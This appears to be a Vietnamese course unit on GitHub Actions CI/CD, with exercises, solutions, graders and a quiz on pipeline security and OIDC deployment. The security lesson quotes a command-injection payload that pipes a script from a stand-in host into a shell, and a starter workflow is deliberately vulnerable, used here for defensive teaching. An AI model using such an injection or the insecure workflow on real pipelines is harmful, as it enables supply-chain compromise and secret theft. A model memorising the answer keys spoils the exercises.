@@unit do-3 | devops | Tự động hóa | CI/CD với GitHub Actions | yaml
@@summary
Mỗi lần đẩy code, máy tự kiểm tra, tự build và tự đưa lên production. Bạn viết pipeline thật, gồm cả phần bảo mật mà nhiều dự án bỏ quên.
@@goals
- Viết workflow chạy kiểm tra cho mỗi pull request
- Chạy trên nhiều phiên bản Node, có cache
- Khóa quyền, ghim action theo SHA để chống tấn công chuỗi cung ứng
- Deploy không cần lưu khóa cloud nhờ OIDC
@@guide
- Tạo một repo nháp và đẩy từng workflow lên. Đọc log thật giúp nhớ lâu hơn nhiều.
- Lỗi YAML hay gặp nhất là thụt dòng. Bấm Đọc thử để xem máy hiểu cấu trúc ra sao.
- Học xong thì so với workflow của một thư viện bạn hay dùng trên GitHub.
@@project
Thêm CI cho một dự án của bạn: lint, kiểm tra kiểu, test. Bật bảo vệ nhánh main để không ai merge được khi CI đỏ, kể cả bạn.
@@docs
- GitHub Actions: Workflow syntax | https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax
- GitHub: Secure use reference | https://docs.github.com/en/actions/reference/security/secure-use
- npm: Trusted publishing | https://docs.npmjs.com/trusted-publishers

@@lesson do-ci | Workflow đầu tiên | easy | 9
@@theory
**CI** (*Continuous Integration*): mỗi thay đổi được kiểm tra tự động và gộp vào nhánh chính thường xuyên. **CD** (*Continuous Delivery/Deployment*): bản đã kiểm tra được đưa ra ngoài tự động.

Workflow là file YAML trong `.github/workflows/`:

```yaml
name: Kiểm tra Python
on:
  push:
    branches: [main]
  pull_request:

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-python@v7
        with:
          python-version: 3.14
      - run: pytest
```

- `on`: khi nào chạy
- `jobs`: các việc, mặc định chạy **song song**, mỗi việc một máy ảo mới tinh
- `steps`: các bước, chạy **lần lượt**. `uses` là dùng action có sẵn, `run` là chạy lệnh
- Một bước lỗi thì cả job dừng và pull request bị đánh dấu đỏ

Máy ảo ban đầu **trống trơn**, chưa có cả code của bạn. Vì vậy bước đầu luôn là `actions/checkout`.
@@task
Viết workflow tên `CI`:

- Chạy khi có pull request, và khi push lên nhánh `main`
- Một job `test` trên `ubuntu-latest`
- Các bước theo thứ tự: `actions/checkout@v7`, `actions/setup-node@v7` với `node-version` là `26` và `cache` là `npm`, rồi `npm ci`, `npm run lint`, `npm test`
@@file
.github/workflows/ci.yml
@@starter
name: CI
on: push
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - run: npm test
@@solution
name: CI
on:
  pull_request:
  push:
    branches: [main]

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: 26
          cache: npm
      - run: npm ci
      - run: npm run lint
      - run: npm test
@@tests
const job = config?.jobs?.test
const buoc = job?.steps ?? []
const vt = (s) => buoc.findIndex((b) => (b.uses ?? b.run ?? '').split('\n').some((x) => x.trim() === s))
test('Chạy khi có pull request và push lên main', () => { expect(config.name).toBe('CI'); expect(config.on).toHaveProperty('pull_request'); expect(config.on.push?.branches).toEqual(['main']) })
test('Job test trên ubuntu-latest', () => { expect(job?.['runs-on']).toBe('ubuntu-latest') })
test('Lấy code về trước tiên', () => { expect(vt('actions/checkout@v7')).toBe(0) })
test('Cài Node 26 có cache', () => { const b = buoc[vt('actions/setup-node@v7')]; expect(String(b?.with?.['node-version'])).toBe('26'); expect(b.with.cache).toBe('npm') })
test('Đủ ba lệnh, đúng thứ tự', () => { const v = ['npm ci', 'npm run lint', 'npm test'].map(vt); expect(v.every((x) => x > 1) && v[0] < v[1] && v[1] < v[2], 'npm ci, lint, test đứng sau setup-node').toBe(true) })
@@hints
- on có hai khóa con: pull_request (để trống sau dấu hai chấm) và push, trong push có branches.
- Mỗi bước là một phần tử mảng, bắt đầu bằng dấu - ngang.
- with nằm thẳng cột với uses, còn node-version và cache thụt vào thêm hai dấu cách.

@@lesson do-ci-nhanh | Ma trận, song song và hủy bản cũ | medium | 12
@@theory
CI chậm thì mọi người ngại chạy. Ba cách làm nhanh hơn:

**Chia job.** Lint, test, build không phụ thuộc nhau thì chạy song song. Phụ thuộc thì dùng `needs`:

```yaml
jobs:
  lint: { ... }
  test: { ... }
  build:
    needs: [lint, test]   # chờ cả hai xanh
```

**Ma trận.** Một job, nhiều cấu hình, chạy cùng lúc:

```yaml
strategy:
  fail-fast: false        # bản này đỏ vẫn chạy tiếp bản kia
  matrix:
    python: [3.13, 3.14]
steps:
  - uses: actions/setup-python@v7
    with:
      python-version: ${{ matrix.python }}
```

**Hủy bản cũ.** Bạn đẩy ba commit liên tiếp, chỉ bản cuối đáng chạy:

```yaml
concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: true
```

Và luôn đặt `timeout-minutes`. Mặc định là 360 phút, một test bị treo có thể đốt hết hạn mức của bạn.
@@task
Nâng cấp workflow:

- Job `lint` và `test` chạy song song. `test` dùng ma trận tên `node` gồm `24` và `26`, `fail-fast: false`
- `setup-node` trong `test` lấy phiên bản từ ma trận
- Job `build` chạy `npm run build`, chỉ khi cả hai xong
- Hủy lần chạy cũ của cùng nhánh
- Mọi job có `timeout-minutes` không quá `15`
@@file
.github/workflows/ci.yml
@@starter
name: CI
on: [pull_request]

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: 26
          cache: npm
      - run: npm ci
      - run: npm run lint
      - run: npm test
      - run: npm run build
@@solution
name: CI
on: [pull_request]

concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: true

jobs:
  lint:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: 26
          cache: npm
      - run: npm ci
      - run: npm run lint

  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    strategy:
      fail-fast: false
      matrix:
        node: [24, 26]
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: ${{ matrix.node }}
          cache: npm
      - run: npm ci
      - run: npm test

  build:
    needs: [lint, test]
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: 26
          cache: npm
      - run: npm ci
      - run: npm run build
@@tests
const { lint, test: thu, build } = config?.jobs ?? {}
const chay = (j, s) => (j?.steps ?? []).some((b) => (b.run ?? '').includes(s))
test('lint và test tách riêng, chạy song song', () => { expect(chay(lint, 'npm run lint') && !chay(lint, 'npm test'), 'job lint').toBe(true); expect(chay(thu, 'npm test') && !chay(thu, 'npm run lint'), 'job test').toBe(true); expect(lint.needs ?? thu.needs).toBeUndefined() })
test('Ma trận hai bản Node', () => { expect(thu?.strategy?.matrix?.node?.map(String)).toEqual(['24', '26']); expect(thu.strategy['fail-fast']).toBe(false) })
test('Dùng giá trị của ma trận', () => { const b = thu.steps.find((x) => x.uses?.startsWith('actions/setup-node')); expect(String(b?.with?.['node-version'])).toMatch(/^\$\{\{\s*matrix\.node\s*\}\}$/) })
test('build chờ cả hai', () => { expect(chay(build, 'npm run build')).toBe(true); expect([build.needs].flat().toSorted()).toEqual(['lint', 'test']) })
test('Hủy lần chạy cũ của cùng nhánh', () => { expect(config.concurrency?.['cancel-in-progress']).toBe(true); expect(config.concurrency.group).toContain('github.ref') })
test('Mỗi job tự đủ và có giới hạn thời gian', () => { for (const [ten, j] of Object.entries(config.jobs)) { expect(j['timeout-minutes'] > 0 && j['timeout-minutes'] <= 15, `timeout-minutes của ${ten}`).toBe(true); expect(chay(j, 'npm ci') && j.steps[0].uses?.startsWith('actions/checkout'), `${ten} có checkout và npm ci`).toBe(true) } })
@@hints
- Mỗi job chạy trên máy mới, nên cả ba đều cần checkout, setup-node và npm ci.
- strategy nằm trong job test, ngang cấp với steps.
- concurrency đặt ở cấp ngoài cùng, ngang với jobs.
- Biểu thức viết trong ${{ }}, ví dụ ${{ matrix.node }}.

@@lesson do-ci-an-toan | Khóa cửa pipeline | hard | 15
@@theory
Pipeline giữ chìa khóa production, nên nó là mục tiêu tấn công. Tháng 3/2025, action `tj-actions/changed-files` bị chiếm: kẻ tấn công **dời các tag** sang bản độc, và hơn 20.000 repo dùng tag đó có nguy cơ lộ bí mật trong log. Cuối năm 2025, sâu Shai-Hulud lan qua hàng trăm gói npm và cũng đi tìm token trong CI.

Bốn việc nên làm:

**1. Ghim action theo commit SHA.** Tag dời được, SHA thì không:

```yaml
- uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
```

Bật Dependabot để nó tự mở pull request cập nhật SHA.

**2. Quyền tối thiểu.** Mỗi lần chạy có một `GITHUB_TOKEN`. Hãy khai báo rõ:

```yaml
permissions:
  contents: read
```

**3. Không nhét dữ liệu người lạ vào lệnh.** Tiêu đề pull request do người ngoài viết. `${{ }}` được **dán thẳng** vào lệnh trước khi chạy, nên tiêu đề `"; curl xau.com | sh; "` sẽ thành lệnh thật:

```yaml
- run: echo "${{ github.event.pull_request.title }}"   # nguy hiểm

- run: echo "$TIEU_DE"                                  # an toàn
  env:
    TIEU_DE: ${{ github.event.pull_request.title }}
```

**4. Tránh `pull_request_target`.** Nó chạy với bí mật của repo. Kết hợp với checkout code của người lạ là trao chìa khóa cho họ. Dùng `pull_request`.
@@task
Workflow dưới đây có đủ bốn lỗi. Sửa lại, giữ nguyên các bước:

- Kích hoạt bằng `pull_request`
- Quyền mặc định chỉ `contents: read`, không thêm quyền nào khác
- Ghim cả hai action theo SHA, kèm chú thích phiên bản:
  - checkout: `3d3c42e5aac5ba805825da76410c181273ba90b1` (v7.0.1)
  - setup-node: `8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce` (v7.2.0)
- Tiêu đề pull request đi qua biến môi trường
- Thêm `persist-credentials: false` cho checkout, để token không nằm lại trên đĩa
@@file
.github/workflows/pr.yml
@@starter
name: PR
on: pull_request_target
permissions: write-all

jobs:
  kiem-tra:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@main
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: actions/setup-node@v7
        with:
          node-version: 26
      - run: echo "Đang kiểm tra ${{ github.event.pull_request.title }}"
      - run: npm ci
      - run: npm test
@@solution
name: PR
on: pull_request
permissions:
  contents: read

jobs:
  kiem-tra:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: 26
      - run: echo "Đang kiểm tra $TIEU_DE"
        env:
          TIEU_DE: ${{ github.event.pull_request.title }}
      - run: npm ci
      - run: npm test
@@tests
const job = Object.values(config?.jobs ?? {})[0]
const buoc = job?.steps ?? []
const dung = (t) => buoc.find((b) => b.uses?.startsWith(t))
const kich = typeof config.on === 'string' ? [config.on] : Array.isArray(config.on) ? config.on : Object.keys(config.on)
test('Dùng pull_request', () => { expect(kich).toEqual(['pull_request']) })
test('Quyền tối thiểu', () => { expect(job.permissions ?? config.permissions).toEqual({ contents: 'read' }); expect(typeof config.permissions === 'string', 'còn permissions dạng write-all').toBe(false) })
test('Mọi action ghim theo SHA đầy đủ', () => { const u = buoc.filter((b) => b.uses); expect(u.length).toBe(2); expect(u.every((b) => /@[0-9a-f]{40}$/.test(b.uses)), 'mọi uses kết thúc bằng SHA 40 ký tự').toBe(true); expect(dung('actions/checkout').uses).toContain('3d3c42e5aac5ba805825da76410c181273ba90b1'); expect(dung('actions/setup-node').uses).toContain('8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce') })
test('Có chú thích phiên bản cho người đọc', () => { expect(source).toMatch(/@3d3c42e\w+\s+#\s*v7\.0\.1/) })
test('Không dán dữ liệu người lạ vào lệnh', () => { expect(buoc.some((b) => /\$\{\{/.test(b.run ?? '')), 'run còn chứa ${{ }}').toBe(false); const b = buoc.find((x) => /echo/.test(x.run ?? '')); const ten = Object.entries(b?.env ?? job.env ?? {}).find(([, v]) => /pull_request\.title/.test(v))?.[0]; expect(!!ten, 'tiêu đề nằm trong env').toBe(true); expect(b.run).toContain('$' + ten) })
test('Token không nằm lại trên đĩa', () => { expect(dung('actions/checkout').with?.['persist-credentials']).toBe(false) })
@@hints
- permissions là object: xuống dòng, thụt vào, contents: read.
- Chú thích trong YAML bắt đầu bằng dấu # có dấu cách phía trước.
- Bước echo thêm env ngang cấp với run, rồi dùng "$TIEU_DE" trong lệnh.
- Bỏ luôn dòng ref: với pull_request, checkout tự lấy đúng code.

@@lesson do-cd | Deploy không cần khóa | hard | 16
@@theory
Cách cũ: tạo khóa AWS, dán vào GitHub Secrets. Khóa đó sống mãi, lộ một lần là mất.

Cách hiện nay là **OIDC**: mỗi lần chạy, GitHub cấp một "thẻ căn cước" ngắn hạn ghi rõ *repo nào, nhánh nào, môi trường nào*. AWS kiểm tra thẻ rồi cấp quyền trong khoảng một giờ. Không có khóa nào được lưu. npm cũng dùng cách này và gọi là *trusted publishing*.

```yaml
permissions:
  id-token: write     # được xin thẻ OIDC
  contents: read
steps:
  - uses: aws-actions/configure-aws-credentials@v6
    with:
      role-to-assume: arn:aws:iam::123456789012:role/ten-role
      aws-region: ap-southeast-1
```

**Environment** thêm cổng duyệt: khai báo `environment: production`, rồi vào phần cài đặt của repo bắt buộc có người duyệt. Lịch sử deploy cũng hiện ở đó.

Hai điều hay bị quên:

- Deploy thì **không** `cancel-in-progress`. Hủy giữa chừng có thể để lại hệ thống nửa cũ nửa mới. Dùng `concurrency` để xếp hàng
- Gắn image theo **commit SHA**, không theo `latest`. Nhờ vậy biết chính xác bản nào đang chạy và lùi lại được

```yaml
run: docker push $KHO/api:${{ github.sha }}
```
@@task
Viết workflow `Deploy`:

- Chạy khi push lên `main`
- `concurrency` nhóm `deploy-production`, `cancel-in-progress: false`
- Job `test`: checkout rồi `npm ci`, `npm test`
- Job `deploy`: chờ `test`, `environment: production`, quyền `id-token: write` và `contents: read` đặt **trong job này**
- `deploy` lấy quyền AWS qua `aws-actions/configure-aws-credentials@v6` với `role-to-assume` là `arn:aws:iam::123456789012:role/deploy-api`, region `ap-southeast-1`
- Bước cuối chạy `./deploy.sh ${{ github.sha }}`

Không dùng `secrets` nào.
@@file
.github/workflows/deploy.yml
@@starter
name: Deploy
on:
  push:
    branches: [main]

jobs:
  deploy:
    runs-on: ubuntu-latest
    env:
      AWS_ACCESS_KEY_ID: ${{ secrets.AWS_ACCESS_KEY_ID }}
      AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_SECRET_ACCESS_KEY }}
    steps:
      - uses: actions/checkout@v7
      - run: ./deploy.sh latest
@@solution
name: Deploy
on:
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: deploy-production
  cancel-in-progress: false

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: 26
          cache: npm
      - run: npm ci
      - run: npm test

  deploy:
    needs: test
    runs-on: ubuntu-latest
    environment: production
    permissions:
      id-token: write
      contents: read
    steps:
      - uses: actions/checkout@v7
      - uses: aws-actions/configure-aws-credentials@v6
        with:
          role-to-assume: arn:aws:iam::123456789012:role/deploy-api
          aws-region: ap-southeast-1
      - run: ./deploy.sh ${{ github.sha }}
@@tests
const { test: thu, deploy } = config?.jobs ?? {}
const tim = (j, s) => (j?.steps ?? []).findIndex((b) => (b.uses ?? b.run ?? '').includes(s))
test('Chỉ chạy khi push lên main', () => { expect(config.on?.push?.branches).toEqual(['main']); expect(Object.keys(config.on)).toEqual(['push']) })
test('Không lưu khóa ở đâu cả', () => { expect(/secrets\.|ACCESS_KEY/.test(source), 'còn dùng secrets hoặc khóa AWS').toBe(false) })
test('Test xanh mới deploy', () => { expect(tim(thu, 'npm ci') >= 0 && tim(thu, 'npm test') > tim(thu, 'npm ci'), 'job test chạy npm ci rồi npm test').toBe(true); expect([deploy?.needs].flat()).toContain('test') })
test('Quyền OIDC chỉ nằm trong job deploy', () => { expect(deploy.permissions).toEqual({ 'id-token': 'write', contents: 'read' }); expect(config.permissions?.['id-token']).toBeUndefined() })
test('Có môi trường production để duyệt', () => { expect(deploy.environment?.name ?? deploy.environment).toBe('production') })
test('Xếp hàng, không hủy giữa chừng', () => { const c = deploy.concurrency ?? config.concurrency; expect(c?.group).toBe('deploy-production'); expect(c['cancel-in-progress']).toBe(false) })
test('Nhận quyền AWS rồi deploy đúng commit', () => { const a = tim(deploy, 'aws-actions/configure-aws-credentials@v6'); const b = tim(deploy, './deploy.sh'); expect(a > 0 && b > a, 'checkout, lấy quyền, rồi deploy').toBe(true); expect(deploy.steps[a].with).toMatchObject({ 'role-to-assume': 'arn:aws:iam::123456789012:role/deploy-api', 'aws-region': 'ap-southeast-1' }); expect(deploy.steps[b].run).toMatch(/\$\{\{\s*github\.sha\s*\}\}/) })
@@hints
- Xóa cả khối env có secrets. OIDC thay thế nó.
- permissions, environment, needs đều nằm trong job deploy, ngang cấp với steps.
- Khi job khai báo permissions, mọi quyền không ghi ra đều bị tắt, nên vẫn cần contents: read để checkout.

@@lesson do-anh-huong | Chỉ test phần bị ảnh hưởng | hard | 16 | js
@@theory
Monorepo có 40 gói. Sửa một chữ trong `web` mà test cả 40 gói thì mất 25 phút. Turborepo, Nx và `pnpm --filter` làm điều này: tìm **gói bị đổi** và mọi gói **phụ thuộc vào nó**, trực tiếp hay gián tiếp.

```text
ui  <-  web        sửa ui thì phải test ui, web, admin
ui  <-  admin      sửa web thì chỉ test web
```

Bài toán là duyệt đồ thị theo chiều **ngược** với mũi tên phụ thuộc.

Rồi còn thứ tự build: `ui` phải xong trước `web`. Các gói không chờ nhau thì build cùng **đợt**. Cách làm: lấy ra mọi gói không còn chờ ai, đó là một đợt, bỏ chúng đi rồi lặp lại. Tên của cách này là **sắp xếp topo**.

File ở gốc repo như `package-lock.json` đổi thì coi như mọi gói đều bị ảnh hưởng.
@@task
Viết `keHoach(goi, fileDoi)`:

- `goi` là object `{ ten: [các gói nó phụ thuộc] }`. File của gói nằm ở `packages/<ten>/...`
- Trả về mảng các **đợt**, mỗi đợt là mảng tên gói sắp theo bảng chữ cái. Gói chỉ nằm trong đợt sau khi mọi phụ thuộc **cũng bị ảnh hưởng** của nó đã ở đợt trước
- Có file nằm ngoài `packages/` thì mọi gói bị ảnh hưởng, trừ file `.md`
- Không gói nào bị ảnh hưởng thì trả `[]`
@@starter
function keHoach(goi, fileDoi) {
  return [Object.keys(goi)]
}

const goi = { ui: [], loi: [], web: ['ui', 'loi'], admin: ['ui'], e2e: ['web'] }
console.log(keHoach(goi, ['packages/ui/nut.tsx']))
@@solution
function keHoach(goi, fileDoi) {
  const canLam = new Set()
  for (const f of fileDoi) {
    const ten = f.match(/^packages\/([^/]+)\//)?.[1]
    if (ten in goi) canLam.add(ten)
    else if (!ten && !f.endsWith('.md')) Object.keys(goi).forEach((g) => canLam.add(g))
  }

  // Lan ngược lên những gói phụ thuộc vào gói đã đổi
  let coThem = true
  while (coThem) {
    coThem = false
    for (const [ten, can] of Object.entries(goi)) {
      if (!canLam.has(ten) && can.some((c) => canLam.has(c))) {
        canLam.add(ten)
        coThem = true
      }
    }
  }

  const dot = []
  const con = new Set(canLam)
  while (con.size) {
    const nay = [...con].filter((g) => !goi[g].some((c) => con.has(c))).sort()
    if (!nay.length) throw new Error('Có phụ thuộc vòng')
    nay.forEach((g) => con.delete(g))
    dot.push(nay)
  }
  return dot
}
@@tests
const goi = { ui: [], loi: [], web: ['ui', 'loi'], admin: ['ui'], e2e: ['web'] }
test('Sửa gói gốc thì lan lên trên', () => { expect(keHoach(goi, ['packages/ui/nut.tsx'])).toEqual([['ui'], ['admin', 'web'], ['e2e']]) })
test('Sửa gói lá thì chỉ mình nó', () => { expect(keHoach(goi, ['packages/admin/trang.tsx'])).toEqual([['admin']]) })
test('Nhiều file, không lặp', () => { expect(keHoach(goi, ['packages/loi/a.ts', 'packages/loi/b.ts', 'packages/admin/c.ts'])).toEqual([['admin', 'loi'], ['web'], ['e2e']]) })
test('Lockfile đổi thì chạy hết', () => { expect(keHoach(goi, ['package-lock.json'])).toEqual([['loi', 'ui'], ['admin', 'web'], ['e2e']]) })
test('Sửa README ở gốc thì không chạy gì', () => { expect(keHoach(goi, ['README.md'])).toEqual([]); expect(keHoach(goi, [])).toEqual([]) })
@@hints
- Bước 1: lấy tên gói từ đường dẫn bằng regex ^packages\/([^/]+)\/
- Bước 2: lặp cho tới khi không thêm được gói nào: gói có phụ thuộc nằm trong tập thì cũng vào tập.
- Bước 3: mỗi đợt là những gói không còn chờ gói nào trong phần chưa làm. Lấy ra, lặp lại.

@@quiz do-3-quiz | Ôn tập
? Vì sao nên ghim action theo SHA thay vì `@v7`?
- SHA tải nhanh hơn
+ Tag có thể bị dời sang code khác, SHA thì luôn trỏ tới đúng một bản
- GitHub bắt buộc như vậy
> Đó chính là cách vụ tj-actions/changed-files năm 2025 xảy ra.
? Continuous Delivery khác Continuous Deployment ở đâu?
+ Delivery luôn sẵn sàng để đưa ra nhưng cần người bấm nút, Deployment thì tự động hoàn toàn
- Delivery dành cho mobile, Deployment dành cho web
- Không khác gì
> Cả hai đều yêu cầu test tự động đáng tin. Khác nhau ở bước cuối có người duyệt hay không.
? Test lúc xanh lúc đỏ dù code không đổi. Cách xử lý nào tốt nhất?
- Chạy lại tới khi xanh
- Xóa test đó
+ Cách ly nó, tìm nguyên nhân như thời gian hay thứ tự chạy, sửa rồi đưa về
> Test chập chờn làm mọi người mất niềm tin và bỏ qua cả lỗi thật.
? Database cần đổi tên cột `ten` thành `ho_ten` mà không dừng dịch vụ. Trình tự nào an toàn?
- Đổi tên cột rồi deploy code mới ngay
+ Thêm cột mới, ghi cả hai, chép dữ liệu cũ, chuyển sang đọc cột mới, sau cùng mới xóa cột cũ
- Dừng database trong lúc đổi
> Gọi là expand and contract. Lúc nào code cũ và code mới cũng chạy được cùng nhau.
? OIDC trong deploy giải quyết vấn đề gì?
- Làm deploy nhanh hơn
- Thay thế cho test
+ Không phải lưu khóa cloud dài hạn trong CI
> Mỗi lần chạy nhận quyền tạm thời, và cloud kiểm tra đúng repo, đúng nhánh mới cấp.
